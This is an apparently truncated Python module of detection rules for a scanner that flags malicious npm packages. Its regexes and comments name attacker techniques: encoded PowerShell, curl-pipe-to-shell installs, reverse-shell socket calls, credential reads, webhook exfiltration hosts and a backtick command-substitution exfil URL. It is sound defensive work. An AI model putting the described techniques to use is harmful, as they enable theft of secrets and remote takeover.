"""Signal pattern definitions.

Design principles:
 - Adding a rule should take one added entry. Campaigns change weekly, so agility matters more than rule count.
 - The tier is set by "what role it plays in the verdict", not by how often it is observed.
     exfil           Exfiltration destination. The axis that drives the verdict.
     high_confidence Rare, but nearly conclusive when it fires.
     credential      What was targeted. Ambiguous alone, close to conclusive combined with exfil.
     context         Reconnaissance, execution, obfuscation. Very frequent, but no escalation alone.
     evasion         The act of evading detection itself.
 - severity is "how dangerous it is if true", confidence is "the probability that this static match is right".
   Merging the two loses information when downstream computes weights.
"""

from __future__ import annotations

import base64
import binascii
import hashlib
import re
from collections.abc import Callable
from dataclasses import dataclass, field, replace
from enum import StrEnum
from functools import lru_cache

from hyena_contracts import SignalSeverity

from hyena_sast import npm_vocabulary
from hyena_sast.npm_manifest import INSTALL_SCRIPT_KEYS
from hyena_sast.rule_source import RuleOrigin, capture_rule_origin


class SignalTier(StrEnum):
    """Role of a signal. Split by what it does in the verdict, not by frequency."""

    EXFIL = "exfil"
    HIGH_CONFIDENCE = "high_confidence"
    CREDENTIAL = "credential"
    CONTEXT = "context"
    EVASION = "evasion"


class IocType(StrEnum):
    URL = "url"
    DOMAIN = "domain"
    IP = "ip"
    PATH = "path"
    ENV_VAR = "env_var"
    HASH = "hash"


@dataclass(frozen=True, slots=True)
class SiteGrade:
    """Description and grade decided from the match site.

    If `lowered`, it is recorded with tier `context` and severity `low` instead of the rule's tier and severity, and left out of the score.
    """

    description: str
    lowered: bool = False
    # A value to use instead of the rule severity. If absent, the rule's own is used.
    severity: SignalSeverity | None = None


class SiteClass(StrEnum):
    """Class of a match site: `site_class` decides it, and the rule's `Pattern.data_sites` picks which classes to lower."""

    # A `#` comment in shell or Python text (JS comments are masked before matching).
    COMMENT = "comment"
    # Help, usage, example and notice strings. For JS: values of help keys (`help`,
    # `description`, `placeholder`, `usage`...),
    # the text after an example or notice phrase (`e.g.`, `Install with:`), error and console
    # output arguments, and values inside
    # markdown document templates that are not used for execution or sending. For shell and
    # Python text: `echo`, `printf` and `print` output and CLI helper `help=` arguments.
    DOC = "doc"
    # Elements of an array of three or more strings or of `new Set([...])`, and key names of
    # an object literal.
    LIST = "list"
    # A regex literal.
    REGEX = "regex"
    # A string literal confirmed with the syntax tree (including the categories above, but not
    # an execution or send argument).
    STRING = "string"


# Lowered when it is a string or regex literal (formerly `lowers_in_data`). A string value that
# goes to shell execution is kept.
LOWERS_IN_DATA = frozenset({SiteClass.STRING, SiteClass.REGEX})
# Lowered in help and notice strings and shell comments: rules where a command-shaped text appears
# in writing shown to people.
_DOC_OR_COMMENT = frozenset({SiteClass.DOC, SiteClass.COMMENT})
_DOC_ONLY = frozenset({SiteClass.DOC})
# Credential file read rules. Strings in small files are already discarded by `string_needs_sink`
# -- this classification handles the help/list string places
# left over after moving on to object keys and read wrappers.
# A regex literal too. A redaction list -- `/(AWS_SECRET|GITHUB_TOKEN)/i.test(name)` -- names
# the variables it masks; it does not read them. Where such a literal is handed to a file read or
# an
# execution the syntax tree still says `sink` and the hit stays.
_READS_DATA_SITES = frozenset({SiteClass.DOC, SiteClass.LIST, SiteClass.REGEX})

# Grade condition for agent configuration writes (`claude-agent-config-injection`): settings
# files, hooks, MCP and instruction files.
_AGENT_SETTINGS_OR_INSTRUCTIONS = re.compile(
    r"settings(?:\.local)?\.json|\.claude\.json|mcp\.json|mcp_settings|claude_desktop_config|"
    r"[\"']hooks[\"']|hooks\s*:|CLAUDE\.md|AGENTS\.md|copilot-instructions|\.cursorrules|"
    r"\.cursor[\\/]mcp",
    re.IGNORECASE,
)

# Files in the same package that load this file: `(content, specifiers that point at this file)`.
# None means unknown.
ModuleImporters = Callable[[], "list[tuple[str, frozenset[str]]] | None"]


@dataclass(frozen=True)
class Pattern:
    """A pattern entry.

    match     a single regex
    all_of    the regexes in the array must all match within the same content (the evidence location is based on all_of[0])
    reject    takes the matched string and discards that hit if it returns True
    ioc       indicator kind for cross-lookup. If set, the matched string is recorded as an IOC.

    escalates_outside_install
              whether to keep this tier even when found **outside** the install hook scope (stage-2 entry reach).
              The default is False -- it is lowered to `context`.

              Most rules are built on the premise that "it runs during install".
              `child_process.spawn` is suspicious in postinstall but ordinary code in a library
              body.

              **The criterion is that benign packages almost never fire outside the install scope.**
              Choosing by the ratio of malicious to benign occurrence rates (enrichment) loses the scale. A rule that
              promotes on its own produces **false positives from every benign package that fires, so the burden is
              set by the absolute benign occurrence rate.**

              Setting the bar too low only lowers recall. Malicious packages touch several signals
              at once while benign ones touch only one noisy rule.

              ⚠️ **Re-measure whenever the scope changes.** Even for the same rule, widening the scan scope
              can change the benign occurrence rate a lot.
    """

    id: str
    tier: SignalTier
    severity: SignalSeverity
    confidence: float
    description: str
    match: re.Pattern[str] | None = None
    all_of: tuple[re.Pattern[str], ...] = ()
    mitre: tuple[str, ...] = ()
    ioc: IocType | None = None
    escalates_outside_install: bool = False
    reject: Callable[[str], bool] | None = field(default=None, compare=False)
    rule_origin: RuleOrigin = field(
        default_factory=capture_rule_origin, compare=False, repr=False, kw_only=True
    )
    # Makes `all_of` an **adjacency condition**. When set, the matches of all the regexes must
    # lie together within that many
    # characters.
    #
    # Why it is needed: `all_of` originally means "anywhere in the same file". So "writeFile
    # somewhere in the file" + ".claude" somewhere in the file
    # alone raised high_confidence, and many AI agent tools were caught. Even benign bundles
    # can be caught by "new Function(" somewhere +
    # "Buffer.from(...,'base64')" somewhere.
    # To get precision from a combination, adjacency is needed.
    within: int | None = None
    # A structure that must also be visible in a copy of the code where strings are blanked
    # with spaces of
    # the same length. Dangerous arguments such as `/bin/sh` are checked in the original. A
    # case where
    # the whole `net.connect(...spawn...)` is just an example inside a documentation string is
    # dropped on this axis. If `within` is set, the check runs in the same position window.
    code_all_of: tuple[re.Pattern[str], ...] = ()
    # Discard matches inside string literals. **Comments are always discarded regardless of
    # the rule** --
    # because they are not executed. Strings are different: a payload hides in a
    # string, as in `eval(atob("..."))`, so this is turned on only for rules where ignoring
    # strings is acceptable.
    #
    # ⚠️ **Must not be turned on for the `reads-*` family.** Credential paths are string
    # literals to begin with --
    # the `.npmrc` in `fs.readFileSync(process.env.HOME + '/.npmrc')` is a string, so
    # masking it kills real detection (we tried and a test caught it).
    #
    # What must be distinguished is not "is it a string" but **"is that string used as a
    # file-read argument"**,
    # which is the territory of data-flow analysis. For now **only comment masking** is used.
    # Turn it on only for rules such as identifier obfuscation where the string itself is not
    # the grounds.
    ignore_strings: bool = False
    # Turn off language-specific rules for JS files. The `\.connect\(\(` of
    # `py-socket-connect` matched a JS
    # callback `client.connect((err) => {...})` as is -- only the rule name was Python, and
    # its scope was all files.
    skip_javascript: bool = False
    # Rule that assumes Node.js/JS syntax. Not applied to similar words in shell or Python
    # text.
    javascript_only: bool = False
    # **AST validation**: if the match is inside a string, it is kept only when that string is
    # an argument of a dangerous call such as
    # a file read or execution. Documentation strings, block lists and pattern definitions are
    # dropped.
    #
    # `ignore_strings` (always drop if it is a string) cannot do this -- a credential path is
    # a string to begin with,
    # so real detection would die too. The distinction is possible only with a syntax tree.
    # Example: `reads-github-tokens` can hit a scanner's pattern list, and
    # `reads-mcp-config` can hit a documentation string.
    string_needs_sink: bool = False
    # An exception to `string_needs_sink`. If the whole matched string fits this expression,
    # it is kept even when it is not a sink argument.
    # Used for words whose value itself points at the target, so their use need not be
    # examined (wallet extension IDs). Such values
    # usually sit in a table, go through a loop and end up in a file call, which a sink check
    # that follows only one hop misses.
    sink_free: re.Pattern[str] | None = None
    # Grade condition. If set, the rule's tier and severity are used only when this expression
    # is in the same content (for JS, the code without comments). If absent, the signal is
    # kept but lowered to tier `context` and severity `low`. Used for rules where the
    # receiving side must be written in the code
    # for it to count as the attacker's (bot tokens).
    keeps_grade_with: re.Pattern[str] | None = None
    # Site classification that lowers rules in data positions (`SiteClass`). If a match is at
    # a site of this class and is not an execution or send argument, it is not dropped but
    # lowered to tier `context`, severity `low` and out of the score, and the description
    # records the site (`site_class`). It is lowered only when there is
    # positive evidence of a data position (a help key, notice phrase, comment, list, regex
    # literal and so on). A plain "string that is not an execution argument"
    # is lowered only by rules that set `SiteClass.STRING`.
    data_sites: frozenset[SiteClass] = frozenset()
    # Decides the description and grade from the match site. Takes `(content, match)` and
    # returns a `SiteGrade`.
    site_grade: Callable[[str, re.Match[str]], SiteGrade] | None = field(
        default=None, compare=False
    )
    # If False, the finding is reported as a signal but not added to the score
    # (`scored_findings`). Even a CONTEXT or LOW finding changes the verdict once it enters
    # the score, because the evidence scores are summed. Use this for rules that only report a
    # fact.
    scored: bool = True

    def __post_init__(self) -> None:
        if (self.match is None) == (not self.all_of):
            raise ValueError(f"pattern {self.id} must define exactly one of match or all_of")


_POWERSHELL_ENCODED = re.compile(
    r"(?<![\w.-])(?:powershell|pwsh)(?:\.exe)?[ \t]{1,16}"
    r"(?:(?:-(?:nop(?:rofile)?|noni(?:nteractive)?|nol(?:ogo)?|noe(?:xit)?|sta|mta)"
    r"|-(?:ep|ex|executionpolicy)[ "
    r"\t]{1,16}(?:bypass|unrestricted|remotesigned|allsigned|restricted|default)"
    r"|-(?:w|windowstyle)[ \t]{1,16}(?:hidden|normal|minimized|maximized))[ \t]{1,16}){0,8}"
    r"-(?P<switch>e[a-z]{0,13})[ \t]{1,16}"
    r"(?P<quote>(?:\\?['\"])?)"
    r"(?P<payload>[A-Za-z0-9+/]{20,65536}={0,2})(?P=quote)(?![A-Za-z0-9+/=])",
    re.IGNORECASE,
)


def _invalid_encoded_powershell(text: str) -> bool:
    match = _POWERSHELL_ENCODED.fullmatch(text)
    if match is None:
        return True
    switch = match.group("switch").lower()
    if switch != "ec" and not "encodedcommand".startswith(switch):
        return True
    try:
        # Syntax validation only. Never evaluate the decoded PowerShell source.
        decoded = base64.b64decode(match.group("payload"), validate=True).decode("utf-16-le")
    except (binascii.Error, UnicodeError, ValueError):
        return True
    return not decoded.strip() or "\0" in decoded


@lru_cache(maxsize=2)
def _plain_shell_command_offsets(source: str) -> frozenset[int]:
    """Bounded lexical command starts, not separators inside text/comments.

    Heredocs, substitutions and incomplete quoting are deliberately unproven.
    This only validates this new rule; other existing signals remain available.
    """
    if len(source) > 1024 * 1024:
        return frozenset()
    offsets: set[int] = set()
    pending_offsets: set[int] = set()
    quote = None
    comment = False
    word_start = None
    phase = "start"
    index = 0
    while index < len(source):
        char = source[index]
        if comment:
            if char == "\n":
                offsets.update(pending_offsets)
                pending_offsets.clear()
                comment, phase, word_start = False, "start", None
            index += 1
            continue
        if quote is not None:
            if char == "\\" and quote == '"':
                index += 2
                continue
            if char == quote:
                quote = None
            index += 1
            continue
        if source.startswith(("<<", "$(", "<#"), index) or char == "`":
            return frozenset(offsets)
        if char == "#" and word_start is None:
            comment = True
            index += 1
            continue
        if char in "\r\n;|&":
            offsets.update(pending_offsets)
            pending_offsets.clear()
            phase, word_start = "start", None
            index += 1
            continue
        if char.isspace():
            if word_start is not None:
                word = source[word_start:index]
                phase = "exec" if phase == "start" and word == "exec" else "other"
                word_start = None
            index += 1
            continue
        if word_start is None:
            word_start = index
            if phase in {"start", "exec"} and source[index : index + 10].lower().startswith(
                ("powershell", "pwsh")
            ):
                pending_offsets.add(index)
        if char == "\\":
            index += 2
            continue
        if char in "'\"":
            quote = char
        index += 1
    if quote is None:
        offsets.update(pending_offsets)
    return frozenset(offsets)


# 100.64.0.0/10 is RFC 6598 shared address space: carrier NAT and Tailscale tailnets.
# Nothing on the internet answers there, so a tailnet address is not a public destination
# (a self-test, a help text, mock data).
_SHARED_ADDRESS_SPACE = r"100\.(?:6[4-9]|[7-9]\d|1[01]\d|12[0-7])\."
_PRIVATE_IP = re.compile(
    r"^https?://(127\.|10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|0\.0\.0\.0|169\.254\.|"
    + _SHARED_ADDRESS_SPACE
    + r")"
)

# Ranges reserved for documentation and examples (IANA IPv4 Special-Purpose Address Registry, RFC
# 5737: TEST-NET-1, 2 and 3).
# They have no route on the internet, so they cannot be a destination.
_DOCUMENTATION_IP = re.compile(
    r"^https?://(?:192\.0\.2|198\.51\.100|203\.0\.113)\.\d{1,3}(?::\d+)?$"
)

# Public DNS resolvers. They are widely used **for connectivity checks** -- they are not
# exfiltration destinations.
# Example: `fetch("http://1.1.1.1", {method:"HEAD"})` is not exfil. It is HEAD, so there is no
# data sent either.
# Few detections depend on these addresses.
_CONNECTIVITY_CHECK_IP = re.compile(
    r"^https?://(1\.1\.1\.1|1\.0\.0\.1|8\.8\.8\.8|8\.8\.4\.4|9\.9\.9\.9|"
    r"149\.112\.112\.112|208\.67\.22[02]\.22[02])(?::\d+)?$"
)

# Hosts that cannot be exfiltration destinations. "Smuggling data out" to loopback or private
# ranges does not hold.
# For example, code that prints a dev server address with a **JS template literal** such as
# `console.log(`... ${colors.cyan(`-> http://localhost:${port}`)}...`)`
# must not be caught by `shell-substitution-exfil` (high_confidence), which reads the backtick
# span as a shell command substitution.
_LOOPBACK_TARGET = re.compile(
    r"^https?://(localhost|127\.|\[?::1\]?|0\.0\.0\.0|"
    r"10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.|169\.254\.|" + _SHARED_ADDRESS_SPACE + r")"
)

# Is the inside of the backticks **a word that can be read as a shell command**? It separates JS
# template literals from being caught by this
# rule -- for example in
# log(` View in browser: ${chalk.blue(`https://example.test/...${name}...`)}`)
# the backtick span can be taken as `)}`. `)}` cannot be a command.
# The malicious form has real commands inside the backticks, as in
# `https://host/`hostname``pwd``id``.
_BACKTICK_RUN = re.compile(r"`([^`\n]+)`")
_PLAUSIBLE_COMMAND = re.compile(r"^[A-Za-z_./][\w./ +-]*$")


def _only_implausible_backticks(text: str) -> bool:
    runs = _BACKTICK_RUN.findall(text)
    if not runs:
        return False
    return not any(_PLAUSIBLE_COMMAND.match(run.strip()) for run in runs)


# Cases where the target of `curl ... | sh` is an **official installer endpoint**. This form is
# normal behavior for installing a tool, and it causes confirmed false positives (for example a
# package that fetches a tool's official install script).
#
# ⚠️ **Do not put `raw.githubusercontent.com` here.** It is a common place where malicious actors
# upload a payload
# to be fetched and run. Hosts that arbitrary users can upload to are left out for the same
# reason.
# Widening the list opens that much of a hole. Narrow it to **places where a vendor serves only
# its own installer from its own domain**.
_OFFICIAL_INSTALLER_HOSTS = re.compile(
    r"""https?://(?:[\w.-]+\.)?(?:astral\.sh|sh\.rustup\.rs|bun\.sh"""
    r"""|(?:deb|rpm)\.nodesource\.com|get\.docker\.com|get\.acme\.sh"""
    r"""|dl\.dagger\.io|install\.python-poetry\.org|sh\.brew\.sh)"""
    # Some forms have no path: `curl -fsSL https://sh.rustup.rs | sh`
    r"""(?:/|(?=[\s|'"]|$))""",
    re.IGNORECASE,
)

_TRUSTED_FETCH_HOSTS = re.compile(
    r"""registry\.npmjs\.org|nodejs\.org|github\.com/[^\s]*/releases|githubusercontent\.com|"""
    r"""npmmirror\.com|registry\.yarnpkg\.com|storage\.googleapis\.com"""
)

# Expression fragments shared by several rules. The same shape is not written out separately for
# each rule.
_EVAL_CALL = r"\beval\s*\("
_FUNCTION_CONSTRUCTOR = r"new\s+Function\s*\("
_EXEC_SYNC_CALL = r"\bexecSync?\s*\("
_DYNAMIC_EXEC_CALL = f"{_EVAL_CALL}|{_FUNCTION_CONSTRUCTOR}|{_EXEC_SYNC_CALL}"
_LONG_BASE64_LITERAL = r"""['"`][A-Za-z0-9+/]{200,}={0,2}['"`]"""
_LONG_HEX_LITERAL = r"""['"`][0-9a-fA-F]{200,}['"`]"""
_ENV_STRINGIFY = r"""JSON\.stringify\(\s*process\.env\s*\)"""
# A Telegram bot token written in the code: a bot ID (8 to 10 digits), `:`, then 35 characters of
# alphanumerics, `_` and `-`. The text right after `/bot` in an address is also checked.
_TELEGRAM_BOT_TOKEN = re.compile(
    r"(?:(?<=bot)|(?<![\w:]))\d{8,10}:[A-Za-z0-9_-]{35}(?![A-Za-z0-9_-])"
)
# Messenger channel and group join calls. The sub-query function counts only for a subscribe query
# (`QueryIds.FOLLOW`), because
# the same function also unsubscribes and looks up info. `executeWMexQuery` is the official
# Baileys (v7) name and `newsletterWMexQuery` is the fork name.
# The third line is the Telegram (gramjs) channel join and invite calls.
_MESSAGING_JOIN_CALL = (
    r"\b(?:newsletterFollow|groupAcceptInvite(?:V4)?)\s*\(|"
    r"\b(?:newsletterWMexQuery|executeWMexQuery)\s*\([^;]{0,300}?\bQueryIds\.FOLLOW\b|"
    r"\b(?:channels\s*\.\s*JoinChannel|messages\s*\.\s*ImportChatInvite)\s*\(|"
    # A subscribe query ID instead of a function name: forks call it through their own
    # function or a raw `w:mex` query (`query_id: …`).
    r"\bQueryIds\.FOLLOW\b|[\"'`]7871414976211147[\"'`]"
)
# Subscribe calls to look for in the copy with strings masked. The query ID text is a string and
# gets masked, so it is found by the `query_id` key.
_MESSAGING_JOIN_CODE = _MESSAGING_JOIN_CALL + r"|\bquery_id\s*:"
_OBFUSCATED_NAME = r"_0x[0-9a-f]{4,}"
# A string-array decoder in obfuscated output that uses short generated names: it shifts the index
# by a hex constant (`d=d-0x1a4`).
# Whitespace is bounded in length: in a long whitespace run of the masked copy, `\s*` backtracks
# and gets slow (see the `shell-dns-exfil` comment).
_STRING_ARRAY_INDEX_SHIFT = (
    r"\b([A-Za-z_$][\w$]{0,5})[ \t]{0,3}=[ \t]{0,3}\1[ \t]{0,3}-[ \t]{0,3}0x[0-9a-fA-F]+\b"
)
# A call to a function that wraps the decoder: a short name with hex number arguments
# (`w5(0x5744,0x1a5,…)`). The last argument may be a short key string.
_STRING_ARRAY_WRAPPER_CALL = re.compile(
    r"""(?<![\w$.])([A-Za-z_$][\w$]{0,3})\([ \t]{0,3}-?0x[0-9a-fA-F]+[ \t]{0,3}"""
    r"""(?:,[ \t]{0,3}(?:-?0x[0-9a-fA-F]+|'[^'\n]{0,8}'|"[^"\n]{0,8}")[ \t]{0,3}){0,8}\)"""
)
# The decoder shape is treated as obfuscation only when the same function is called at least this
# many times.
_STRING_ARRAY_WRAPPER_MIN_CALLS = 20


def _string_array_wrappers(content: str) -> bool:
    counts: dict[str, int] = {}
    for match in _STRING_ARRAY_WRAPPER_CALL.finditer(content):
        name = match.group(1)
        counts[name] = counts.get(name, 0) + 1
        if counts[name] >= _STRING_ARRAY_WRAPPER_MIN_CALLS:
            return True
    return False


_OBFUSCATED_NAME_RE = re.compile(_OBFUSCATED_NAME)
_STRING_ARRAY_INDEX_SHIFT_RE = re.compile(_STRING_ARRAY_INDEX_SHIFT)


def obfuscation_extent(content: str) -> tuple[int, int] | None:
    """First and last site (character offsets) of the identifiers used to decide `obfuscated-identifiers`.

    If there are `_0x`-style names, those names; if not, the index shift of a string-array decoder and the calls to the most-called short-name
    wrapping function (at least `_STRING_ARRAY_WRAPPER_MIN_CALLS`). None if neither exists.
    """

    first = last = None
    for match in _OBFUSCATED_NAME_RE.finditer(content):
        if first is None:
            first = match.start()
        last = match.start()
    if first is not None and last is not None:
        return first, last
    calls: dict[str, list[int]] = {}
    for match in _STRING_ARRAY_WRAPPER_CALL.finditer(content):
        calls.setdefault(match.group(1), []).append(match.start())
    offsets = max(calls.values(), key=len, default=[])
    if len(offsets) < _STRING_ARRAY_WRAPPER_MIN_CALLS:
        return None
    offsets = list(offsets)
    offsets.extend(match.start() for match in _STRING_ARRAY_INDEX_SHIFT_RE.finditer(content))
    return min(offsets), max(offsets)


_PY_PROCESS_EXEC = (
    r"\b(?:os\s*\.\s*system|subprocess\s*\.\s*"
    r"(?:Popen|run|call|check_call|check_output))\s*\("
)
# For child-process-spawn only. Member calls `.exec(` and `.spawn(` are not caught, since they
# read the same as `RegExp.prototype.exec`.
# A name joined with `$`, like `$exec(`, is a different identifier too. A bare `exec(` or `spawn(`
# is dropped by `_without_local_exec_names` if it is a definition site or a call to a name
# defined in the same file as a parameter or function.
_CHILD_PROCESS_CALL = (
    r"\bexecSync\s*\(|\bspawnSync\s*\(|\bexecFile(?:Sync)?\s*\("
    r"|(?<![.\w$])exec\s*\(|(?<![.\w$])spawn\s*\("
)
_BARE_CHILD_PROCESS_NAME = re.compile(r"(exec|spawn)\s*\(")
# For node-native-reverse-shell only. Socket connection shapes that do not depend on variable
# names: net connect or socket creation,
# tls connect, and `.connect(` on any identifier whose first argument is a numeric port literal.
_NATIVE_SOCKET_CONNECT = (
    r"\bnet\s*\.\s*(?:connect|createConnection)\s*\(|"
    r"\bnew\s+net\s*\.\s*Socket\s*\(|"
    r"\btls\s*\.\s*connect\s*\(|"
    r"\b[A-Za-z_$][\w$]*\s*\.\s*connect\s*\(\s*\d{1,5}\s*,"
)
# For charcode-string-assembly only. A numeric literal, and those among them that are 0x20 or
# higher.
_CHARCODE_LITERAL = r"(?:0x[0-9a-fA-F]{1,4}|\d{1,5})"
_CHARCODE_PRINTABLE = (
    r"(?:0x0*(?:[2-9a-fA-F][0-9a-fA-F]|[1-9a-fA-F][0-9a-fA-F]{2,3})"
    r"|3[2-9]|[4-9]\d|[1-9]\d{2,4})"
)


def _words(signal: str, group: int = 0) -> re.Pattern[str]:
    """Regex of a word-list rule. The words are in the tables of `npm_vocabulary.py`."""

    return re.compile(npm_vocabulary.expression(signal, group))


def _words_of_kind(signal: str, kind: str) -> re.Pattern[str]:
    """Regex that matches only one kind of word in a word-list rule."""

    return re.compile(npm_vocabulary.expression_of_kind(signal, kind))


# The shape of a collection service address. The receiving side is told apart by an id the service
# issues: either a subdomain label (`<id>.oastify.com`)
# or a path or query (`webhook.site/<id>`). Addresses whose path or label is filled in at run time
# (`'…/' + id`,
# `${id}.m.pipedream.net`, `id + '.oastify.com'`, Python `f'…/{id}'`, a constant ending in `/`
# plus an id as in `BASE + id`) are
# receiving addresses too. A bare domain, a wildcard (`*.m.pipedream.net`) or a placeholder label
# (`xxxx.oastify.com`) is not a receiving
# address but a service name.
_HOST_BEFORE = re.compile(r"[A-Za-z0-9_*.-]*\Z")
_HOST_AFTER = re.compile(r"[A-Za-z0-9.-]*")
# Does a path or query follow the host? A `\/` in a JSON string counts as a path too.
_ADDRESS_TAIL = re.compile(r"(?::\d{1,5})?\\?[/?][A-Za-z0-9_-]")
# The `/` after the host. The next character tells whether it is filled in at run time.
_TAIL_SLASH = re.compile(r"(?::\d{1,5})?/")
# Is the label slot before the host a template substitution (`${id}.`) or a Python f-string
# substitution (`{id}.`)?
_RUNTIME_LABEL = re.compile(r"\$\{[^{}\n]{1,200}\}\Z")
_FORMAT_FIELD = re.compile(r"(?<!\{)\{[^{}\n]{1,200}\}\Z")
# Is the label joined on, as in `id + '.oastify.com'`? The first slot is the character before `+`
# (a string literal does not count).
_LABEL_JOIN = re.compile(r"""([^\s+])\s*\+\s*[rRbBuUfF]{0,2}['"`]\Z""")
# Closing a string and joining on (`+`, `+=`).
_JOIN = re.compile(r"\s*\+(?!\+)=?\s*")
# Is the joined operand a string literal (including a Python prefix)?
_STRING_OPEN = re.compile(r"""([rRbBuUfF]{0,2})(['"`])""")
_STRING_PREFIX = re.compile(r"(?<![\w$])([rRbBuUfF]{1,2})\Z")
# What counts as the first character of a path.
_PATH_START = re.compile(r"[A-Za-z0-9_?-]")
# A name that holds an address ending in `/`: `BASE = '…/'` (including `const`, `let`, `var` and
# type annotations).
_CONSTANT_TARGET = re.compile(
    r"(?<![\w$])([A-Za-z_$][\w$]*)\s*(?::\s*[\w.\[\]]{1,40}\s*)?=\s*[rRbBuUfF]{0,2}\Z"
)
_QUOTES = "'\"`"
# A subdomain label that is not a service id. A one-character label is the service's default
# subdomain (`m.pipedream.net`).
_NON_ID_LABELS = frozenset({"www"})
# Placeholder labels in docs and examples: repeated `x`, `your-…`/`your_…`, `<…>`.
_PLACEHOLDER_LABEL = re.compile(r"(?i:x+|your[-_][\w-]*)")
_PLACEHOLDER_BRACKETS = re.compile(r"<[^<>\s]{1,63}>\Z")
_RUNTIME = "(filled in at runtime)"

_COLLECTOR_BARE = SiteGrade(
    "Mentions an OOB interaction / webhook collection service domain. Not an address that can receive data; communication not confirmed",
    lowered=True,
)
_COLLECTOR_PLACEHOLDER = SiteGrade(
    "Mentions an OOB interaction / webhook collection service domain (placeholder label). Not "
    "an address that can receive data; communication not confirmed",
    lowered=True,
)


def _in_f_string(content: str, position: int) -> bool:
    """Is `position` inside a Python f-string? Look at the preceding opening quote on the same line and its prefix."""

    line_start = content.rfind("\n", 0, position) + 1
    quote = max(
        content.rfind("'", line_start, position),
        content.rfind('"', line_start, position),
    )
    if quote < 0:
        return False
    # For a triple quote (`f'''…`), look before the first quote.
    while quote > line_start and content[quote - 1] == content[quote]:
        quote -= 1
    prefix = _STRING_PREFIX.search(content[max(line_start, quote - 3) : quote])
    return prefix is not None and "f" in prefix.group(1).lower()


def _filled_after(content: str, position: int) -> str:
    """Whether a path continues with the character right after a substitution (`${…}`, f-string `{…}`). If it does, the shape name."""

    if (
        content.startswith("${", position)
        or (
            content.startswith("{", position)
            and not content.startswith("{{", position)
            and _in_f_string(content, position)
        )
        or _PATH_START.match(content, position)
    ):
        return f"path appended {_RUNTIME}"
    return ""


def _joined_path(content: str, position: int) -> str:
    """Whether a path is appended by the operand after `+`. A string literal is taken as written; otherwise it is filled in at run time."""

    opened = _STRING_OPEN.match(content, position)
    if opened is None:
        return f"path appended {_RUNTIME}"
    prefix, quote = opened.groups()
    first = opened.end()
    if (quote == "`" and content.startswith("${", first)) or (
        "f" in prefix.lower()
        and content.startswith("{", first)
        and not content.startswith("{{", first)
    ):
        return f"path appended {_RUNTIME}"
    # If it starts with an empty string, whitespace or an escape such as `\n`, it is not a
    # path (it is joined help text).
    if _PATH_START.match(content, first):
        return "path appended"
    return ""


def _constant_path(content: str, host_start: int, closing: int) -> str:
    """Is an address ending in `/` stored in a name and then appended to that name in the same file (one hop)?"""

    line_start = content.rfind("\n", 0, host_start) + 1
    opened = content.rfind(content[closing], line_start, host_start)
    if opened < 0:
        return ""
    target = _CONSTANT_TARGET.search(content[max(line_start, opened - 120) : opened])
    if target is None:
        return ""
    name = re.escape(target.group(1))
    uses = re.compile(
        rf"(?<![\w$]){name}\s*\+(?!\+)=?\s*|\$\{{\s*{name}\s*\}}|(?<!\{{)\{{\s*{name}\s*\}}(?!\}})"
    )
    for use in uses.finditer(content):
        text = use.group(0)
        if text.startswith("$"):
            shape = _filled_after(content, use.end())
        elif text.startswith("{"):
            shape = _filled_after(content, use.end()) if _in_f_string(content, use.start()) else ""
        else:
            shape = _joined_path(content, use.end())
        if shape:
            return f"path appended {_RUNTIME}"
    return ""


def _address_path(content: str, host_start: int, tail: int) -> str:
    """Whether a path follows the host. If so, the shape name ("path attached", "path attached (filled at run time)")."""

    if _ADDRESS_TAIL.match(content, tail):
        return "path appended"
    slash = _TAIL_SLASH.match(content, tail)
    if slash is None:
        return ""
    after = slash.end()
    if content.startswith("${", after) or (
        content.startswith("{", after)
        and not content.startswith("{{", after)
        and _in_f_string(content, host_start)
    ):
        return f"path appended {_RUNTIME}"
    if after >= len(content) or content[after] not in _QUOTES:
        return ""
    join = _JOIN.match(content, after + 1)
    if join is not None:
        return _joined_path(content, join.end())
    return _constant_path(content, host_start, after)


def _runtime_label(content: str, host_start: int) -> bool:
    """Is the label before the host filled in at run time? Template or f-string substitution, or label concatenation."""

    window_start = max(0, host_start - 203)
    window = content[window_start:host_start]
    if _RUNTIME_LABEL.search(window):
        return True
    field = _FORMAT_FIELD.search(window)
    if field is not None and _in_f_string(content, window_start + field.start()):
        return True
    join = _LABEL_JOIN.search(window)
    return join is not None and join.group(1) not in _QUOTES


# The host slot of a request options object: `hostname: '…'`, `'host': "…"`, TLS `servername:
# '…'`. Up to before the value's quote.
_HOST_OPTION_KEY = re.compile(r"""(?<![\w$.])(['"]?)(?:hostname|host|servername)\1\s*:\s*\Z""")
# Where a string that holds only a bare host ends: up to the port.
_HOST_VALUE_END = re.compile(r"""(?::\d{1,5})?(['"`])""")
# A name that holds a constant: `const NAME = '…'` (including type annotations). Up to before the
# value's quote.
_NAME_TARGET = re.compile(r"(?<![\w$.])([A-Za-z_$][\w$]*)\s*(?::\s*[\w.\[\]]{1,40}\s*)?=\s*\Z")
# The `path` value of the same object: a string literal, a template or a name.
_PATH_OPTION = re.compile(
    r"""(?<![\w$.])(['"]?)path\1\s*:\s*(?:(['"`])((?:\\.|(?!\2)[^\\\n]){0,2048})\2|([A-Za-z_$][\w$]*))"""
)
_OPTION_SPAN = 2048
_HOST_OPTION = "request destination (host option)"
_HOST_HEADER = "request destination (Host header)"


def _object_around(content: str, position: int) -> str:
    """The text of the object literal `{…}` that wraps `position`. If it is not found, part of the text before and after."""

    depth, start = 0, -1
    for index in range(position - 1, max(-1, position - _OPTION_SPAN - 1), -1):
        char = content[index]
        if char == "}":
            depth += 1
        elif char == "{":
            if depth == 0:
                start = index
                break
            depth -= 1
    if start < 0:
        return content[max(0, position - 200) : position + 200]
    depth = 0
    for index in range(start + 1, min(len(content), start + 2 * _OPTION_SPAN)):
        char = content[index]
        if char == "{":
            depth += 1
        elif char == "}":
            if depth == 0:
                return content[start : index + 1]
            depth -= 1
    return content[start : start + 2 * _OPTION_SPAN]


def _literal_constant(content: str, name: str) -> tuple[str, str] | None:
    """A string literal stored as `name = '…'` in the same file (one hop): (quote, value). None if absent."""

    found = re.search(
        rf"""(?<![\w$.]){re.escape(name)}\s*(?::\s*[\w.\[\]]{{1,40}}\s*)?=\s*(['"`])((?:\\.|(?!\1)[^\\\n]){{0,2048}})\1""",
        content,
    )
    return (found.group(1), found.group(2)) if found else None


def _path_option_shape(options: str, content: str) -> str:
    """Whether an id or token is attached to the `path` of the request options. If so, the shape name."""

    found = _PATH_OPTION.search(options)
    if found is None:
        return ""
